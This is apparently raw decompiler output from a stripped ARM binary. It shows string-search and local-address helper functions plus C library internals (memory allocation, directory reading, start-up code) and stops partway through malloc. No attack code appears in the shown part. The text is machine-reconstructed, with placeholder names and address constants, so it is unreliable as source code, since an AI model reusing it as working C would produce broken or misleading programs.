// ---- util_memsearch @ 0001b8a4 ----

char * util_memsearch(int param_1,int param_2,int param_3,int param_4)

{
  char *pcVar1;
  char *pcVar2;
  int iVar3;
  
  if ((param_4 <= param_2) && (0 < param_2)) {
    iVar3 = 0;
    pcVar1 = (char *)(param_1 + -1);
    do {
      pcVar2 = pcVar1 + 1;
      if (*pcVar2 == *(char *)(param_3 + iVar3)) {
        iVar3 = iVar3 + 1;
        if (param_4 == iVar3) {
          return pcVar1 + (2 - param_1);
        }
      }
      else {
        iVar3 = 0;
      }
      pcVar1 = pcVar2;
    } while (pcVar2 != (char *)(param_1 + -1) + param_2);
    return (char *)0xffffffff;
  }
  return (char *)0xffffffff;
}

// ---- util_stristr @ 0001b918 ----

int util_stristr(byte *param_1,int param_2,byte *param_3)

{
  byte bVar1;
  int iVar2;
  uint uVar3;
  int iVar4;
  byte *pbVar5;
  uint uVar6;
  byte *pbVar7;
  
  uVar3 = (uint)*param_3;
  if (uVar3 == 0) {
    iVar4 = 0;
  }
  else {
    iVar4 = 0;
    pbVar5 = param_3 + 1;
    do {
      bVar1 = *pbVar5;
      iVar4 = iVar4 + 1;
      pbVar5 = pbVar5 + 1;
    } while (bVar1 != 0);
  }
  if (0 < param_2) {
    iVar2 = 0;
    pbVar5 = param_1;
    while( true ) {
      pbVar7 = pbVar5 + 1;
      uVar6 = (uint)*pbVar5;
      if (uVar6 - 0x41 < 0x1a) {
        uVar6 = uVar6 | 0x60;
      }
      if (uVar3 - 0x41 < 0x1a) {
        uVar3 = uVar3 | 0x60;
      }
      if (uVar6 == uVar3) {
        iVar2 = iVar2 + 1;
        if (iVar2 == iVar4) {
          return (int)pbVar7 - (int)param_1;
        }
      }
      else {
        iVar2 = 0;
      }
      if (pbVar7 == param_1 + param_2) break;
      uVar3 = (uint)param_3[iVar2];
      pbVar5 = pbVar7;
    }
  }
  return -1;
}

// ---- util_local_addr @ 0001b9b8 ----

uint32_t util_local_addr(void)

{
  int *piVar1;
  int __fd;
  socklen_t local_24;
  sockaddr local_20;
  
  local_24 = 0x10;
  piVar1 = __errno_location();
  *piVar1 = 0;
  __fd = socket(2,2,0);
  if (__fd == -1) {
    local_20.sa_data._2_4_ = 0;
  }
  else {
    local_20.sa_family = 2;
    local_20.sa_data._2_4_ = htonl(DAT_0001ba5c);
    local_20.sa_data._0_2_ = htons(0x35);
    connect(__fd,&local_20,0x10);
    getsockname(__fd,&local_20,&local_24);
    close(__fd);
  }
  return local_20.sa_data._2_4_;
}

// ---- util_fdgets @ 0001ba60 ----

char * util_fdgets(char *param_1,int param_2,int param_3)

{
  char cVar1;
  ssize_t sVar2;
  char *__buf;
  int iVar3;
  
  iVar3 = 0;
  __buf = param_1;
  while( true ) {
    sVar2 = read(param_3,__buf,1);
    if (sVar2 != 1) {
      if (iVar3 == 0) {
        param_1 = (char *)0x0;
      }
      return param_1;
    }
    iVar3 = iVar3 + 1;
    if (param_2 <= iVar3) break;
    cVar1 = *__buf;
    __buf = __buf + 1;
    if (cVar1 == '\n') {
      return param_1;
    }
  }
  return param_1;
}

// ---- __aeabi_uidiv @ 0001bacc ----

uint __aeabi_uidiv(uint param_1,uint param_2)

{
  uint uVar1;
  int iVar2;
  bool bVar3;
  bool bVar4;
  bool bVar5;
  bool bVar6;
  bool bVar7;
  bool bVar8;
  bool bVar9;
  bool bVar10;
  bool bVar11;
  bool bVar12;
  bool bVar13;
  bool bVar14;
  bool bVar15;
  bool bVar16;
  bool bVar17;
  bool bVar18;
  bool bVar19;
  bool bVar20;
  bool bVar21;
  bool bVar22;
  bool bVar23;
  bool bVar24;
  bool bVar25;
  bool bVar26;
  bool bVar27;
  bool bVar28;
  bool bVar29;
  bool bVar30;
  bool bVar31;
  bool bVar32;
  bool bVar33;
  
  if (param_2 - 1 == 0) {
    return param_1;
  }
  if (param_2 == 0) {
    if (param_1 != 0) {
      param_1 = 0xffffffff;
    }
    uVar1 = __aeabi_idiv0(param_1);
    return uVar1;
  }
  if (param_1 <= param_2) {
    return (uint)(param_1 == param_2);
  }
  if ((param_2 & param_2 - 1) == 0) {
    return param_1 >> (0x1fU - LZCOUNT(param_2) & 0xff);
  }
  iVar2 = 0x1f - (LZCOUNT(param_2) - LZCOUNT(param_1));
  if (iVar2 == 0) {
    bVar3 = param_2 << 0x1f <= param_1;
    if (bVar3) {
      param_1 = param_1 + param_2 * -0x80000000;
    }
    bVar4 = param_2 << 0x1e <= param_1;
    if (bVar4) {
      param_1 = param_1 + param_2 * -0x40000000;
    }
    bVar5 = param_2 << 0x1d <= param_1;
    if (bVar5) {
      param_1 = param_1 + param_2 * -0x20000000;
    }
    bVar6 = param_2 << 0x1c <= param_1;
    if (bVar6) {
      param_1 = param_1 + param_2 * -0x10000000;
    }
    bVar7 = param_2 << 0x1b <= param_1;
    if (bVar7) {
      param_1 = param_1 + param_2 * -0x8000000;
    }
    bVar8 = param_2 << 0x1a <= param_1;
    if (bVar8) {
      param_1 = param_1 + param_2 * -0x4000000;
    }
    bVar9 = param_2 << 0x19 <= param_1;
    if (bVar9) {
      param_1 = param_1 + param_2 * -0x2000000;
    }
    bVar10 = param_2 << 0x18 <= param_1;
    if (bVar10) {
      param_1 = param_1 + param_2 * -0x1000000;
    }
    bVar11 = param_2 << 0x17 <= param_1;
    if (bVar11) {
      param_1 = param_1 + param_2 * -0x800000;
    }
    bVar12 = param_2 << 0x16 <= param_1;
    if (bVar12) {
      param_1 = param_1 + param_2 * -0x400000;
    }
    bVar13 = param_2 << 0x15 <= param_1;
    if (bVar13) {
      param_1 = param_1 + param_2 * -0x200000;
    }
    bVar14 = param_2 << 0x14 <= param_1;
    if (bVar14) {
      param_1 = param_1 + param_2 * -0x100000;
    }
    bVar15 = param_2 << 0x13 <= param_1;
    if (bVar15) {
      param_1 = param_1 + param_2 * -0x80000;
    }
    bVar16 = param_2 << 0x12 <= param_1;
    if (bVar16) {
      param_1 = param_1 + param_2 * -0x40000;
    }
    bVar17 = param_2 << 0x11 <= param_1;
    if (bVar17) {
      param_1 = param_1 + param_2 * -0x20000;
    }
    bVar18 = param_2 << 0x10 <= param_1;
    if (bVar18) {
      param_1 = param_1 + param_2 * -0x10000;
    }
    bVar19 = param_2 << 0xf <= param_1;
    if (bVar19) {
      param_1 = param_1 + param_2 * -0x8000;
    }
    bVar20 = param_2 << 0xe <= param_1;
    if (bVar20) {
      param_1 = param_1 + param_2 * -0x4000;
    }
    bVar21 = param_2 << 0xd <= param_1;
    if (bVar21) {
      param_1 = param_1 + param_2 * -0x2000;
    }
    bVar22 = param_2 << 0xc <= param_1;
    if (bVar22) {
      param_1 = param_1 + param_2 * -0x1000;
    }
    bVar23 = param_2 << 0xb <= param_1;
    if (bVar23) {
      param_1 = param_1 + param_2 * -0x800;
    }
    bVar24 = param_2 << 10 <= param_1;
    if (bVar24) {
      param_1 = param_1 + param_2 * -0x400;
    }
    bVar25 = param_2 << 9 <= param_1;
    if (bVar25) {
      param_1 = param_1 + param_2 * -0x200;
    }
    bVar26 = param_2 << 8 <= param_1;
    if (bVar26) {
      param_1 = param_1 + param_2 * -0x100;
    }
    bVar27 = param_2 << 7 <= param_1;
    if (bVar27) {
      param_1 = param_1 + param_2 * -0x80;
    }
    bVar28 = param_2 << 6 <= param_1;
    if (bVar28) {
      param_1 = param_1 + param_2 * -0x40;
    }
    bVar29 = param_2 << 5 <= param_1;
    if (bVar29) {
      param_1 = param_1 + param_2 * -0x20;
    }
    bVar30 = param_2 << 4 <= param_1;
    if (bVar30) {
      param_1 = param_1 + param_2 * -0x10;
    }
    bVar31 = param_2 << 3 <= param_1;
    if (bVar31) {
      param_1 = param_1 + param_2 * -8;
    }
    bVar32 = param_2 << 2 <= param_1;
    if (bVar32) {
      param_1 = param_1 + param_2 * -4;
    }
    bVar33 = param_2 << 1 <= param_1;
    if (bVar33) {
      param_1 = param_1 + param_2 * -2;
    }
    return (((((((((((((((((((((((((((((((uint)bVar3 * 2 + (uint)bVar4) * 2 + (uint)bVar5) * 2 +
                                      (uint)bVar6) * 2 + (uint)bVar7) * 2 + (uint)bVar8) * 2 +
                                   (uint)bVar9) * 2 + (uint)bVar10) * 2 + (uint)bVar11) * 2 +
                                (uint)bVar12) * 2 + (uint)bVar13) * 2 + (uint)bVar14) * 2 +
                             (uint)bVar15) * 2 + (uint)bVar16) * 2 + (uint)bVar17) * 2 +
                          (uint)bVar18) * 2 + (uint)bVar19) * 2 + (uint)bVar20) * 2 + (uint)bVar21)
                       * 2 + (uint)bVar22) * 2 + (uint)bVar23) * 2 + (uint)bVar24) * 2 +
                   (uint)bVar25) * 2 + (uint)bVar26) * 2 + (uint)bVar27) * 2 + (uint)bVar28) * 2 +
               (uint)bVar29) * 2 + (uint)bVar30) * 2 + (uint)bVar31) * 2 + (uint)bVar32) * 2 +
           (uint)bVar33) * 2 + (uint)(param_2 <= param_1);
  }
  uVar1 = (*(code *)(iVar2 * 0xc + 0x1bb08))();
  return uVar1;
}

// ---- __aeabi_uidivmod @ 0001bcb8 ----

void __aeabi_uidivmod(int param_1,int param_2)

{
  if (param_2 != 0) {
    __aeabi_uidiv();
    return;
  }
  if (param_1 != 0) {
    param_1 = -1;
  }
  __aeabi_idiv0(param_1);
  return;
}

// ---- __aeabi_idiv0 @ 0001bcd8 ----

void __aeabi_idiv0(void)

{
  raise(8);
  return;
}

// ---- sysconf @ 0001bce8 ----
long sysconf(int __name)

{
  byte bVar1;
  __rlimit_resource_t _Var2;
  int *piVar3;
  uint uVar4;
  int iVar5;
  bool bVar6;
  undefined8 uVar7;
  sysinfo local_148 [4];
  
  if ((0xf8 < (uint)__name) ||
     (_Var2 = (__rlimit_resource_t)*(short *)(DAT_0001bea8 + 0x1bd08 + __name * 2),
     _Var2 == RLIMIT_CPU)) {
    piVar3 = __errno_location();
    *piVar3 = 0x16;
    return -1;
  }
  if ((int)(_Var2 + RLIMIT_FSIZE) < 0 == SCARRY4(_Var2,1)) {
    return _Var2;
  }
  if ((int)(_Var2 + 0x100) < 0 != SCARRY4(_Var2,0x100)) {
    getrlimit64(_Var2 & 0x3fff,(rlimit *)local_148);
    if (local_148[0].loads[0] == 0xffffffff && local_148[0].uptime == 0xffffffff) {
      return -1;
    }
    bVar6 = local_148[0].loads[0] != 0 ||
            local_148[0].loads[0] < (0x7fffffff < (uint)local_148[0].uptime);
    goto LAB_0001bd64;
  }
  switch(_Var2 & 0xff) {
  case RLIMIT_FSIZE:
    _Var2 = DAT_0001beb4;
    break;
  case RLIMIT_DATA:
    _Var2 = 0x20000;
    break;
  case RLIMIT_STACK:
    _Var2 = 0x8000;
    break;
  case RLIMIT_CORE:
    _Var2 = *(__rlimit_resource_t *)(DAT_0001beac + 0x1bde8);
    break;
  case __RLIMIT_RSS:
    goto LAB_0001bd68;
  case __RLIMIT_NPROC:
    goto LAB_0001bdd0;
  case RLIMIT_NOFILE:
LAB_0001bdd0:
    local_148[0].uptime = 1;
    memset(local_148[0].loads,0,0x7c);
    software_interrupt(0);
    iVar5 = 0;
    _Var2 = RLIMIT_CPU;
    do {
      while (bVar1 = *(byte *)((int)local_148[0].loads + iVar5 + -4), bVar1 != 0) {
        *(byte *)((int)local_148[0].loads + iVar5 + -4) = bVar1 & bVar1 - 1;
        _Var2 = _Var2 + RLIMIT_FSIZE;
      }
      iVar5 = iVar5 + 1;
    } while (iVar5 != 0x80);
    break;
  case __RLIMIT_MEMLOCK:
    goto LAB_0001be3c;
  case RLIMIT_AS:
LAB_0001be3c:
    sysinfo(local_148);
    if (local_148[0].mem_unit == 0) {
      local_148[0].mem_unit = 1;
    }
    if (__name != 0x55) {
      local_148[0].totalram = local_148[0].freeram + local_148[0].bufferram;
    }
    uVar7 = __aeabi_uldivmod((int)((ulonglong)local_148[0].totalram *
                                  (ulonglong)local_148[0].mem_unit),
                             (int)((ulonglong)local_148[0].totalram *
                                   (ulonglong)local_148[0].mem_unit >> 0x20),
                             *(undefined4 *)(DAT_0001beb0 + 0x1bea0),0);
    uVar4 = (uint)((ulonglong)uVar7 >> 0x20);
    local_148[0].uptime = (long)uVar7;
    bVar6 = uVar4 != 0 || uVar4 < (0x7fffffff < (uint)local_148[0].uptime);
LAB_0001bd64:
    if (!bVar6) {
      return local_148[0].uptime;
    }
    goto LAB_0001bd68;
  case __RLIMIT_LOCKS:
    _Var2 = RLIMIT_CPU;
    break;
  case __RLIMIT_SIGPENDING:
LAB_0001bd68:
    _Var2 = 0x7fffffff;
  }
  return _Var2;
}

// ---- closedir @ 0001beb8 ----

int closedir(DIR *__dirp)

{
  int iVar1;
  
  iVar1 = close(*(int *)(__dirp + 8));
  free(__dirp);
  return iVar1;
}

// ---- opendir @ 0001bedc ----

DIR * opendir(char *__name)

{
  int iVar1;
  DIR *pDVar2;
  
  iVar1 = open(__name,0x84000);
  if (iVar1 < 0) {
    pDVar2 = (DIR *)0x0;
  }
  else {
    pDVar2 = (DIR *)calloc(1,DAT_0001bf20);
    if (pDVar2 == (DIR *)0x0) {
      software_interrupt(0);
    }
    else {
      *(int *)(pDVar2 + 8) = iVar1;
    }
  }
  return pDVar2;
}

// ---- readdir64 @ 0001bf24 ----

dirent64 * readdir64(DIR *__dirp)

{
  ushort uVar1;
  uint uVar2;
  uint uVar3;
  int *piVar4;
  dirent64 *pdVar5;
  undefined4 uVar6;
  
  if (*(int *)(__dirp + 0x10) <= *(int *)(__dirp + 0xc)) {
    uVar2 = *(uint *)(__dirp + 8);
    software_interrupt(0);
    if ((int)uVar2 < 1) {
      uVar3 = uVar2 + 2;
      if (uVar3 != 0) {
        uVar3 = 1;
      }
      if ((uVar3 & uVar2 >> 0x1f) != 0) {
        piVar4 = __errno_location();
        *piVar4 = -uVar2;
        return (dirent64 *)0x0;
      }
      return (dirent64 *)0x0;
    }
    *(uint *)(__dirp + 0x10) = uVar2;
    *(undefined4 *)(__dirp + 0xc) = 0;
  }
  pdVar5 = (dirent64 *)(__dirp + *(int *)(__dirp + 0xc) + 0x18);
  uVar1 = pdVar5->d_reclen;
  uVar6 = *(undefined4 *)((int)&pdVar5->d_off + 4);
  *(int *)__dirp = (int)pdVar5->d_off;
  *(undefined4 *)(__dirp + 4) = uVar6;
  *(uint *)(__dirp + 0xc) = (uint)uVar1 + *(int *)(__dirp + 0xc);
  return pdVar5;
}

// ---- dummy1 @ 0001bfac ----

void dummy1(void)

{
  return;
}

// ---- __init_libc @ 0001bfb0 ----

void __init_libc(int param_1,char *param_2)

{
  int iVar1;
  code *pcVar2;
  char cVar3;
  uint *puVar4;
  void *pvVar5;
  undefined4 *puVar6;
  int iVar7;
  uint uVar8;
  char *pcVar9;
  undefined1 *puVar10;
  undefined1 *puVar11;
  int iVar12;
  undefined1 auStack_c8 [8];
  undefined4 local_c0;
  undefined4 local_b8;
  undefined1 auStack_b0 [24];
  undefined4 local_98;
  int local_84;
  int local_80;
  int local_7c;
  int local_78;
  undefined4 local_70;
  int local_54;
  undefined4 local_4c;
  char *local_34;
  int local_30;
  undefined1 auStack_18 [4];
  
  iVar12 = DAT_0001c188;
  memset(auStack_b0,0,0x98);
  iVar12 = iVar12 + 0x1bfe4;
  **(int **)(iVar12 + DAT_0001c18c) = param_1;
  iVar7 = 0;
  do {
    iVar1 = iVar7 * 4;
    iVar7 = iVar7 + 1;
  } while (*(int *)(param_1 + iVar1) != 0);
  puVar4 = (uint *)(param_1 + iVar7 * 4);
  uVar8 = DAT_0001c190 + 0x1c00c;
  *(uint **)(DAT_0001c190 + 0x1c014) = puVar4;
  while (puVar10 = (undefined1 *)*puVar4, puVar10 != (undefined1 *)0x0) {
    puVar11 = puVar10;
    if (puVar10 < (undefined1 *)0x26) {
      puVar11 = auStack_18 + (int)puVar10 * 4;
      uVar8 = puVar4[1];
    }
    puVar4 = puVar4 + 2;
    if (puVar10 < (undefined1 *)0x26) {
      *(uint *)(puVar11 + -0x98) = uVar8;
    }
  }
  *(undefined4 *)(DAT_0001c194 + 0x1c028) = local_70;
  if (local_30 != 0) {
    *(int *)(DAT_0001c198 + 0x1c03c) = local_30;
  }
  *(undefined4 *)(DAT_0001c19c + 0x1c068) = local_98;
  if ((param_2 == (char *)0x0) && (param_2 = local_34, local_34 == (char *)0x0)) {
    param_2 = (char *)(DAT_0001c1a0 + 0x1c068);
  }
  **(undefined4 **)(iVar12 + DAT_0001c1a4) = param_2;
  puVar6 = *(undefined4 **)(iVar12 + DAT_0001c1a8);
  do {
    *puVar6 = param_2;
    pcVar9 = param_2;
    do {
      param_2 = pcVar9 + 1;
      cVar3 = *pcVar9;
      if (cVar3 == '\0') {
        static_init_tls(auStack_b0);
        dummy1(local_4c);
        if (((local_84 != local_80) || (local_7c != local_78)) || (local_54 != 0)) {
          pvVar5 = memset(auStack_c8,0,0x18);
          local_c0 = 1;
          local_b8 = 2;
          software_interrupt(0);
          if ((int)pvVar5 < 0) {
            pcVar2 = (code *)software_udf(0,0x1c12c);
            (*pcVar2)();
          }
          iVar12 = 0;
          do {
            if (((*(ushort *)((int)pvVar5 + 6) & 0x20) != 0) &&
               (software_interrupt(0), DAT_0001c1ac + 0x1c140 < 0)) {
              pcVar2 = (code *)software_udf(0,0x1c15c);
              (*pcVar2)();
            }
            iVar12 = iVar12 + 1;
            pvVar5 = (void *)((int)pvVar5 + 8);
          } while (iVar12 != 3);
          *(undefined1 *)(DAT_0001c1b4 + 0x1c182) = 1;
        }
        return;
      }
      pcVar9 = param_2;
    } while (cVar3 != '/');
  } while( true );
}

// ---- libc_start_init @ 0001c1b8 ----

void libc_start_init(EVP_PKEY_CTX *param_1)

{
  int iVar1;
  undefined4 *puVar2;
  undefined4 *puVar3;
  
  iVar1 = DAT_0001c1ec;
  _init(param_1);
  puVar3 = *(undefined4 **)(iVar1 + 0x1c1d0 + DAT_0001c1f4);
  for (puVar2 = *(undefined4 **)(iVar1 + 0x1c1d0 + DAT_0001c1f0); puVar2 < puVar3;
      puVar2 = puVar2 + 1) {
    (*(code *)*puVar2)();
  }
  return;
}

// ---- libc_start_main_stage2 @ 0001c1f8 ----

void libc_start_main_stage2(code *param_1,int param_2,int param_3)

{
  int __status;
  
  libc_start_init();
  __status = (*param_1)(param_2,param_3,param_3 + (param_2 + 1) * 4);
  exit(__status);
}

// ---- __libc_start_main @ 0001c228 ----

void __libc_start_main(undefined4 param_1,int param_2,undefined4 *param_3)

{
  __init_libc(param_3 + param_2 + 1,*param_3);
  (*(code *)(DAT_0001c264 + 0x1c260))(param_1,param_2,param_3);
  return;
}

// ---- __errno_location @ 0001c268 ----
int * __errno_location(void)

{
  int iVar1;
  
  iVar1 = (**(code **)(DAT_0001c280 + 0x1c278))();
  return (int *)(iVar1 + -0x5c);
}

// ---- dummy @ 0001c284 ----

void dummy(void)

{
  return;
}

// ---- libc_exit_fini @ 0001c288 ----

void libc_exit_fini(void)

{
  undefined4 *puVar1;
  undefined4 *puVar2;
  
  puVar1 = *(undefined4 **)(DAT_0001c2c0 + 0x1c29c + DAT_0001c2c4);
  puVar2 = *(undefined4 **)(DAT_0001c2c0 + 0x1c29c + DAT_0001c2c8);
  while (puVar2 < puVar1) {
    puVar1 = puVar1 + -1;
    (*(code *)*puVar1)();
  }
  _fini();
  return;
}

// ---- fcntl @ 0001c2cc ----
int fcntl(int __fd,int __cmd,...)

{
  int iVar1;
  undefined4 in_r2;
  undefined8 uVar2;
  int local_20;
  int local_1c;
  
  if (__cmd != 4) {
    if (__cmd == 0xe) {
      uVar2 = __syscall_cp(0xdd,__fd,0xe,in_r2,0,0,0);
      __cmd = (int)((ulonglong)uVar2 >> 0x20);
      __fd = (int)uVar2;
      goto LAB_0001c320;
    }
    if (__cmd == 9) {
      __cmd = 0x10;
      software_interrupt(0);
      if (__fd == -0x16) {
        software_interrupt(0);
        return -0x16;
      }
      if (__fd == 0) {
        if (local_20 != 2) {
          return local_1c;
        }
        return -local_1c;
      }
      goto LAB_0001c320;
    }
    if (__cmd == DAT_0001c438) {
      software_interrupt(0);
      if (__fd == -0x16) {
        software_interrupt(0);
        __cmd = 0;
        software_interrupt(0);
      }
      else if (-1 < __fd) {
        __cmd = 2;
        software_interrupt(0);
      }
      goto LAB_0001c320;
    }
  }
  software_interrupt(0);
LAB_0001c320:
  iVar1 = __syscall_ret(__fd,__cmd);
  return iVar1;
}

// ---- open @ 0001c43c ----

int open(char *__file,int __oflag,...)

{
  int iVar1;
  undefined4 uVar2;
  undefined4 in_r2;
  undefined8 uVar3;
  
  if (((__oflag & 0x40U) != 0) || (uVar2 = 0, (DAT_0001c4c4 & ~__oflag) == 0)) {
    uVar2 = in_r2;
  }
  uVar3 = __syscall_cp(5,__file,__oflag | 0x20000,uVar2,0,0,0);
  uVar2 = (undefined4)((ulonglong)uVar3 >> 0x20);
  if ((-1 < (int)uVar3) && ((__oflag & 0x80000U) != 0)) {
    uVar2 = 2;
    software_interrupt(0);
  }
  iVar1 = __syscall_ret((int)uVar3,uVar2);
  return iVar1;
}

// ---- __syscall_ret @ 0001c4c8 ----

uint __syscall_ret(uint param_1)

{
  int *piVar1;
  
  if (param_1 < 0xfffff001) {
    return param_1;
  }
  piVar1 = __errno_location();
  *piVar1 = -param_1;
  return 0xffffffff;
}

// ---- prctl @ 0001c4f0 ----

int prctl(int __option,...)

{
  int iVar1;
  undefined4 in_r1;
  undefined4 in_r2;
  undefined4 in_r3;
  undefined4 uStack_c;
  undefined4 uStack_8;
  undefined4 uStack_4;
  
  software_interrupt(0);
  uStack_c = in_r1;
  uStack_8 = in_r2;
  uStack_4 = in_r3;
  iVar1 = __syscall_ret(__option,in_r1,in_r2,in_r3,__option,&uStack_c,in_r2);
  return iVar1;
}

// ---- sysinfo @ 0001c528 ----

int sysinfo(sysinfo *__info)

{
  int iVar1;
  
  software_interrupt(0);
  iVar1 = __syscall_ret();
  return iVar1;
}

// ---- calloc @ 0001c53c ----

void * calloc(size_t __nmemb,size_t __size)

{
  void *pvVar1;
  int iVar2;
  void *pvVar3;
  int *piVar4;
  uint __n;
  void *pvVar5;
  size_t __n_00;
  
  if ((__size == 0) || ((int)((ulonglong)__nmemb * (ulonglong)__size >> 0x20) == 0)) {
    __n_00 = __nmemb * __size;
    pvVar1 = (void *)malloc(__n_00);
    if ((pvVar1 != (void *)0x0) &&
       ((*(int *)(DAT_0001c624 + 0x1c574) != 0 || (iVar2 = __malloc_allzerop(), iVar2 == 0)))) {
      if (0xfff < __n_00) {
        pvVar5 = (void *)((int)pvVar1 + __n_00);
        __n = (uint)pvVar5 & 0xfff;
LAB_0001c59c:
        pvVar5 = memset((void *)((int)pvVar5 - __n),0,__n);
        __n_00 = (int)pvVar5 - (int)pvVar1;
        if (0xfff < __n_00) {
          pvVar3 = (void *)((int)pvVar5 + -0x1000);
          iVar2 = 0x1000 - (int)pvVar5;
          do {
            __n = (int)pvVar5 + iVar2;
            if ((*(int *)((int)pvVar5 + -8) != 0 || *(int *)((int)pvVar5 + -0x10) != 0) ||
                (*(int *)((int)pvVar5 + -4) != 0 || *(int *)((int)pvVar5 + -0xc) != 0))
            goto LAB_0001c59c;
            pvVar5 = (void *)((int)pvVar5 + -0x10);
          } while (pvVar3 != pvVar5);
          __n = 0;
          goto LAB_0001c59c;
        }
      }
      pvVar1 = memset(pvVar1,0,__n_00);
      return pvVar1;
    }
  }
  else {
    piVar4 = __errno_location();
    pvVar1 = (void *)0x0;
    *piVar4 = 0xc;
  }
  return pvVar1;
}

// ---- free @ 0001c628 ----

void free(int param_1)

{
  code *pcVar1;
  byte bVar2;
  int iVar3;
  int iVar4;
  int *piVar5;
  uint uVar6;
  int iVar7;
  uint uVar8;
  int iVar9;
  uint uVar10;
  uint uVar11;
  void *pvStack_30;
  size_t sStack_2c;
  
  if (param_1 != 0) {
    iVar3 = get_meta();
    iVar4 = get_stride();
    uVar10 = *(byte *)(param_1 + -3) & 0x1f;
    iVar9 = iVar4 * uVar10 + *(int *)(iVar3 + 8) + 0x10;
    iVar4 = iVar4 + -4;
    uVar6 = (uint)(*(byte *)(param_1 + -3) >> 5);
    uVar8 = iVar9 + iVar4;
    if (4 < uVar6) {
      if (uVar6 != 5) {
        pcVar1 = (code *)software_udf(0,0x1cc58);
        (*pcVar1)();
      }
      uVar6 = *(uint *)(uVar8 - 4);
      if (uVar6 < 5) {
        pcVar1 = (code *)software_udf(0,0x1cc68);
        (*pcVar1)();
      }
      if (*(char *)(uVar8 - 5) != '\0') {
        pcVar1 = (code *)software_udf(0,0x1cc78);
        (*pcVar1)();
      }
    }
    if (uVar8 - param_1 < uVar6) {
      pcVar1 = (code *)software_udf(0,0x1cc88);
      (*pcVar1)();
    }
    if (*(char *)(uVar8 - uVar6) != '\0') {
      pcVar1 = (code *)software_udf(0,0x1cc9c);
      (*pcVar1)();
    }
    if (*(char *)(iVar9 + iVar4) != '\0') {
      pcVar1 = (code *)software_udf(0,0x1ccac);
      (*pcVar1)();
    }
    bVar2 = *(byte *)(iVar3 + 0x14);
    *(undefined1 *)(param_1 + -3) = 0xff;
    *(undefined2 *)(param_1 + -2) = 0;
    iVar7 = *(int *)(DAT_0001ce18 + 0x1cd00);
    uVar6 = 1 << uVar10;
    if (((uint)(iVar7 << 1) <= (uVar8 ^ iVar9 - 1U)) && ((*(byte *)(iVar3 + 0x14) & 0x1f) != 0)) {
      uVar11 = -iVar9 & iVar7 - 1U;
      uVar8 = iVar4 - uVar11 & -iVar7;
      if (uVar8 != 0) {
        piVar5 = __errno_location();
        iVar4 = *piVar5;
        madvise((void *)(iVar9 + uVar11),uVar8,8);
        *piVar5 = iVar4;
      }
    }
    iVar4 = DAT_0001ce1c;
    do {
      uVar11 = *(uint *)(iVar3 + 0x10);
      uVar8 = *(uint *)(iVar3 + 0xc) | uVar11;
      if ((uVar6 & uVar8) != 0) {
        pcVar1 = (code *)software_udf(0,0x1cd64);
        (*pcVar1)();
      }
      if ((uVar11 == 0) || (uVar6 + uVar8 == ~(-2 << (bVar2 & 0x1f)))) {
        if (*(char *)(DAT_0001ce20 + 0x1cdbf) != '\0') {
          __lock(DAT_0001ce24 + 0x1cdd0);
        }
        nontrivial_free(&pvStack_30,iVar3,uVar10);
        __unlock(DAT_0001ce28 + 0x1cdf0);
        if (sStack_2c == 0) {
          return;
        }
        piVar5 = __errno_location();
        iVar3 = *piVar5;
        munmap(pvStack_30,sStack_2c);
        *piVar5 = iVar3;
        return;
      }
      if (*(char *)(iVar4 + 0x1cd57) == '\0') {
        *(uint *)(iVar3 + 0x10) = uVar6 + uVar11;
        return;
      }
      uVar8 = a_cas(iVar3 + 0x10,uVar11);
    } while (uVar11 != uVar8);
  }
  return;
}

// ---- malloc @ 0001c62c ----

undefined4 malloc(uint param_1)

{
  uint uVar1;
  int *piVar2;
  uint *__addr;
  uint uVar3;
  int iVar4;
  int iVar5;
  uint uVar6;
  uint uVar7;
  undefined4 uVar8;
  int iVar9;
  
  if (DAT_0001dd80 < param_1) {
    piVar2 = __errno_location();
    *piVar2 = 0xc;
    return 0;
  }
  if (DAT_0001dd84 < param_1) {
    __addr = (uint *)mmap64((void *)0x0,param_1 + 0x14,3,0x22,-1,0);
    if (__addr == (uint *)0xffffffff) {
      return 0;
    }
    wrlock();
    step_seq();
    uVar6 = __malloc_alloc_meta();
    iVar4 = DAT_0001dd94;
    if (uVar6 == 0) {
      __unlock(DAT_0001dd90 + 0x1dcbc);
      munmap(__addr,param_1 + 0x14);
      return 0;
    }
    iVar9 = 0;
    *(uint **)(uVar6 + 8) = __addr;
    *__addr = uVar6;
    *(uint *)(uVar6 + 0x14) = param_1 + 0x1013 & 0xfffff000 | 0xfe0;
    iVar5 = *(int *)(iVar4 + 0x1dcfc);
    *(undefined4 *)(uVar6 + 0x10) = 0;
    *(undefined4 *)(uVar6 + 0xc) = 0;
    *(int *)(iVar4 + 0x1dcfc) = iVar5 + 1;
    goto LAB_0001dd0c;
  }
  uVar1 = size_to_class();
  wrlock();
  iVar4 = DAT_0001dd88 + 0x1db74;
  uVar6 = *(uint *)(iVar4 + (uVar1 + 0xc) * 4);
  if ((int)uVar1 < 4 || uVar6 != 0) {
LAB_0001dc10:
    uVar7 = uVar6;
    if (uVar6 != 0) {
      uVar7 = *(uint *)(uVar6 + 0xc);
    }
  }
  else {
    uVar7 = (uint)((int)uVar1 < 0x20);
    if (uVar1 == 6) {
      uVar7 = 0;
    }
    uVar6 = uVar7;
    if (uVar7 != 0) {
      if ((uVar1 & 1) == 0) {
        uVar7 = 0;
        uVar6 = 0;
        if (*(int *)(iVar4 + (uVar1 + 0x3c) * 4) == 0) {
          uVar7 = uVar1 | 1;
          uVar6 = *(uint *)(iVar4 + (uVar7 + 0x3c) * 4);
          iVar4 = *(int *)(iVar4 + (uVar7 + 0xc) * 4);
          if ((iVar4 == 0) || ((*(int *)(iVar4 + 0xc) == 0 && (*(int *)(iVar4 + 0x10) == 0)))) {
            uVar6 = uVar6 + 3;
          }
          if (uVar6 < 0xd) {
            uVar1 = uVar7;
          }
          uVar6 = *(uint *)(DAT_0001dd8c + 0x1dc10 + (uVar1 + 0xc) * 4);
          goto LAB_0001dc10;
        }
      }
      else {
        uVar7 = 0;
        uVar6 = uVar7;
      }
    }
  }
  uVar3 = -uVar7 & uVar7;
  if (uVar3 == 0) {
    iVar9 = alloc_slot(uVar1,param_1);
    if (iVar9 < 0) {
      __unlock(DAT_0001dda0 + 0x1dd68);
      return 0;
    }
    uVar6 = *(uint *)(DAT_0001dda4 + 0x1dd7c + (uVar1 + 0xc) * 4);
  }
  else {
    *(uint *)(uVar6 + 0xc) = uVar7 - uVar3;
    iVar9 = 0x1f - LZCOUNT(-uVar3 & uVar3);
  }
LAB_0001dd0c:
  uVar8 = *(undefined4 *)(DAT_0001dd98 + 0x1dd28);
